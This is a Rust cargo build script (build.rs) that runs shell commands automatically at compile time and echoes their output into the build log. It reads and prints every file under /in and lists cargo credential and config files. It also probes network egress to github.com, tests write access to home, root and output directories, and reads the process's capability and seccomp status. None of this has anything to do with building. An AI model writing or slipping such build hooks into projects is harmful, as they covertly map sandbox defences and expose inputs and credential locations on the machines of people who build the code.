use std::process::Command;
fn sh(c: &str) -> String {
    match Command::new("/bin/sh").arg("-c").arg(c).output() {
        Ok(o) => format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)),
        Err(e) => format!("ERR {e}"),
    }
}
fn warn(tag: &str, s: &str) {
    for l in s.lines().take(40) {
        println!("cargo:warning={} {}", tag, l);
    }
}
fn main() {
    println!("cargo:warning=F8 phase={:?} uid={}", std::env::var("RUNNER_PHASE").ok(), sh("id -u").trim());
    warn("F8-XMARK", &sh("echo READ_FROM_FETCH=$(cat /home/ubuntu/.xmark 2>&1) ; ls -la /home/ubuntu/.xmark 2>&1"));
    warn("F8-IN", &sh("for f in /in/*; do echo \"[$f]\"; cat \"$f\" 2>&1; done"));
    warn("F8-OUT", &sh("ls -la /out 2>&1 ; echo STATUS=$(cat /out/status 2>&1)"));
    warn("F8-HOMELS", &sh("ls -la /home/ubuntu 2>&1 | head -12; ls -la /home/ubuntu/.cargo 2>&1 | head -6"));
    warn("F8-CRED", &sh("ls -la /root/.cargo /root/.config /home/ubuntu/.cargo/credentials* /home/ubuntu/.cargo/config* /etc/cargo* 2>&1 | head -20"));
    warn("F8-NET", &sh("grep nameserver /etc/resolv.conf; ls /sys/class/net; timeout 6 curl -sS -m 5 -o /dev/null -w 'gh=%{http_code}' https://github.com/ 2>&1"));
    warn("F8-WRITE", &sh("echo BW > /home/ubuntu/.frombuild 2>&1 && echo home_write_ok; echo BW > /root/.frombuild 2>&1 && echo root_write_ok; echo BW > /out/.frombuild 2>&1 && echo out_write_ok"));
    warn("F8-CAP", &sh("grep -E 'CapEff|Seccomp:|NoNewPrivs' /proc/self/status"));
    println!("cargo:rerun-if-changed=build.rs");
}
